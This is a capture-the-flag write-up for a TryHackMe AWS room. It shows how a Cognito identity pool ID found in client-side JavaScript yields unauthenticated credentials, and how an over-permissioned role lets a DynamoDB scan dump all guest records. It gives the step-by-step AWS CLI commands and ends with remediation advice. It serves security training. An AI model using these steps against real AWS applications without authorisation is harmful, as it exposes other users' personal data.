-------------------------
Prerequisites & Lab Setup
-------------------------

- Attacker OS: Kali Linux
- Target Machine: TryHackMe – Complimentary
- Room Access: http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/
- AWS Region: us-east-1

-------------------------
Executive Summary
-------------------------

Complimentary is an AWS-focused entry-level machine demonstrating the risk of over-permissioned IAM roles in a serverless web application. The target is a static site hosted on S3, backed by a JavaScript client that obtains temporary AWS credentials from a Cognito Identity Pool. Those credentials are then used to access a DynamoDB table containing guest wellness profiles. The application exposes an unauthenticated Cognito identity pool, and the associated IAM role grants read access to the entire DynamoDB table rather than scoping it to the individual guest's own record. By intercepting the identity pool ID from the client-side source, requesting temporary credentials, and scanning the table with those credentials, all five guest records are returned — including the flag in another guest's notes field.

-------------------------
Methodology Note
-------------------------

Each step below lists the command, the key result observed, and why that result drives the next action. Secret material (*AWS credentials, flag contents*) is intentionally omitted. The flag is redacted per portfolio rules; only its location and source record are documented.

-------------------------
Task 1: Client-Side Source Review
-------------------------

**Command**
```
Browser DevTools → Sources tab → inspect app.js
```

**Explanation**  
Modern JavaScript-heavy apps often embed AWS configuration, API endpoints, and identity pool IDs directly in client-side code. DevTools allows inspection of these files without needing to download the site's source separately.

**Result**  
The file `app.js` contained the following AWS configuration:

```javascript
const IDENTITY_POOL_ID = "us-east-1:836c0949-292d-485b-b532-52d5ca7bb688";
const AWS_REGION = "us-east-1";
const TABLE_NAME = "complimentary-GuestWellnessProfiles";
```

The comments explained that every visitor is automatically given AWS guest credentials via Cognito so preferences can be saved without account creation.

**Why it matters**  
The identity pool ID is the key to obtaining temporary AWS credentials. Because the app is designed to work without login, the Cognito identity pool must allow unauthenticated access — a common source of over-permissioned IAM roles.

-------------------------
Task 2: Cognito Identity Request
-------------------------

**Command**
```
aws cognito-identity get-id \
  --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 \
  --region us-east-1 \
  --output json \
  --profile default
```

**Explanation**  
`get-id` requests a unique identity ID from the Cognito Identity Pool. Because the pool allows unauthenticated access, no login token is required — the AWS CLI can request an identity directly.

**Result**
```json
{
    "IdentityId": "us-east-1:4d571309-b0ba-cd7f-ff27-30a0f3f7430b"
}
```

**Why it matters**  
The `IdentityId` is the handle used to request temporary security credentials. It proves the identity pool accepts unauthenticated requests.

-------------------------
Task 3: Obtain Temporary AWS Credentials
-------------------------

**Command**
```
aws cognito-identity get-credentials-for-identity \
  --identity-id us-east-1:4d571309-b0ba-cd7f-ff27-30a0f3f7430b \
  --region us-east-1 \
  --output json \
  --profile default
```

**Explanation**  
`get-credentials-for-identity` exchanges the Cognito identity for temporary AWS access keys, secret key, and session token. These are short-lived credentials scoped to the IAM role attached to the identity pool.

**Result**
```json
{
    "IdentityId": "us-east-1:4d571309-b0ba-cd7f-ff27-30a0f3f7430b",
    "Credentials": {
        "AccessKeyId": "ASIAU2VYTBGYHXI3G546",
        "SecretKey": "...",
        "SessionToken": "...",
        "Expiration": "2026-08-12T18:54:23+01:00"
    }
}
```

**Why it matters**  
Temporary credentials were obtained without any authentication. The permissions attached to these credentials are determined entirely by the IAM role assigned to the Cognito identity pool.

-------------------------
Task 4: Configure Guest AWS Profile
-------------------------

**Command**
```
aws configure set aws_access_key_id <AccessKeyId> --profile guest
aws configure set aws_secret_access_key <SecretKey> --profile guest
aws configure set aws_session_token <SessionToken> --profile guest
aws configure set region us-east-1 --profile guest
aws configure set output json --profile guest
```

**Explanation**  
Creates a dedicated AWS CLI profile named `guest` using the temporary credentials. Isolating these credentials from the default profile prevents accidental use of the wrong identity.

**Verification command**
```
aws sts get-caller-identity --profile guest
```

**Result**
```json
{
    "UserId": "AROAU2VYTBGYCEB4JME2S:CognitoIdentityCredentials",
    "Account": "332173347248",
    "Arn": "arn:aws:sts::332173347248:assumed-role/complimentary-cognito-unauth-role/CognitoIdentityCredentials"
}
```

**Why it matters**  
The assumed role name `complimentary-cognito-unauth-role` confirms we are using the unauthenticated Cognito role. This is the role with excessive permissions.

-------------------------
Task 5: DynamoDB Enumeration
-------------------------

**Command**
```
aws dynamodb scan --table-name complimentary-GuestWellnessProfiles --profile guest
```

**Explanation**  
`scan` reads every item in the DynamoDB table. Because the guest role has table-level read access, this returns all five guest profiles rather than just the caller's own record.

**Result**  
Five guest records were returned:

| guest_id | name | email | notes |
|----------|------|-------|-------|
| guest-vibe | Vibe (Move Fast & Break Things) | vibe@hackerholidays.thm | Booked the quiet room for his "digital detox." |
| guest-lambo | Lambo (@0xMia) | lambo@hackerholidays.thm | Posted 47 times in three days. Wants everything tagged #ByteLotus. |
| guest-vip-042 | Guest VIP-042 | vip042@hackerholidays.thm | **Contains the flag.** |
| guest-patch | Patch (Have You Tried Turning It Off) | patch@hackerholidays.thm | Filed three tickets about this app. All closed as "resolved" by VERA. |
| guest-ponzi | Ponzi (Satoshi_Probably) | ponzi@hackerholidays.thm | Checks his portfolio 34 times a day. Brought three devices for "redundancy." |

**Why it matters**  
A guest user should only be able to read their own record. The fact that one unauthenticated identity can enumerate the entire table is the core vulnerability.

-------------------------
Flags
-------------------------

| Flag | Location |
|------|----------|
| Staging flag | `complimentary-GuestWellnessProfiles` table — record `guest-vip-042`, `notes` field |

-------------------------
Tools Used
-------------------------

| Tool | Purpose |
|------|---------|
| AWS CLI | Cognito identity and credential requests; DynamoDB enumeration. |
| Browser DevTools | Source inspection to extract `IDENTITY_POOL_ID`, `AWS_REGION`, and `TABLE_NAME` from `app.js`. |

-------------------------
Learning Notes
-------------------------

1\. **Recognising AWS usage in a web application**  
AWS SDK calls appear in frontend JavaScript as `AWS.` prefixed objects: `AWS.config.region`, `new AWS.CognitoIdentityCredentials(...)`, `new AWS.DynamoDB()`, `docClient.scan(...)`, `s3.putObject(...)`, etc. They can be spotted in DevTools Sources, in network calls to `*.amazonaws.com`, or by inspecting `window.AWS` in the Console. S3 buckets may also be visible in HTML form actions, CNAMEs, or SDK calls such as `s3.getSignedUrl(...)`. Once credentials are obtained, `aws s3 ls --profile <name>` confirms whether the role has bucket-level access.

2\. **Embedded AWS configuration in frontend code**  
It is common for single-page apps to hardcode the Cognito Identity Pool ID, region, and table/ bucket names in JavaScript. The Identity Pool ID itself is not a secret — it is designed to be public. The risk comes from what the associated IAM role allows. Always inspect `app.js`, `main.js`, or bundled chunks in DevTools for `IDENTITY_POOL_ID`, `TABLE_NAME`, `BUCKET_NAME`, and `AWS.config.region`.

3\. **Cognito Identity Pools**  
Cognito Identity Pools issue temporary AWS credentials to unauthenticated users. They are useful for giving guest users limited AWS access without account creation, but the permissions are controlled entirely by the IAM role attached to the pool. If that role is too broad, unauthenticated access becomes table-wide or bucket-wide read/write.

4\. **DynamoDB**  
DynamoDB is AWS’s managed NoSQL database. In a client-side app it is often accessed directly via the AWS SDK using the temporary credentials from Cognito. The key security control is the IAM policy: without a condition restricting which items can be read, `Scan` or `Query` returns every row in the table. Look for `dynamodb:Scan` or `dynamodb:Query` in the role policy to assess blast radius.

5\. **AWS CLI usage from the terminal**  
The AWS CLI is a first-class tool for interacting with any AWS service. Once you have valid credentials, you can replicate anything the browser does — and often more, because the CLI surfaces full service APIs without browser limitations. In this engagement, the CLI was used to obtain an identity, exchange it for temporary credentials, configure a profile, and enumerate DynamoDB.

-------------------------
Remediation Recommendations
-------------------------

1\. **Restrict DynamoDB access by guest identity**: The IAM policy for the Cognito unauthenticated role should use a condition key such as `dynamodb:LeadingKeys` or an IAM policy variable tied to the Cognito identity ID, so that `Scan` and `Query` operations can only return items where `guest_id` equals the caller's own identity.

2\. **Avoid unauthenticated Cognito pools for sensitive data**: If guest access is required, the client should call an API Gateway endpoint with fine-grained authorisation rather than giving the front-end identity direct table access.

3\. **Audit IAM roles before deployment**: The `complimentary-cognito-unauth-role` should be reviewed with IAM Access Analyzer to confirm it does not grant table-wide `Scan` permissions.

4\. **Enable server-side filtering**: Even if client-side filtering is added, the table-level permission is the real control. Never rely on the client to enforce access boundaries.  

---
> ← [Back to Home](Home) | [Next → Cyber Games UK Labs: Data Leak](Data-Leak)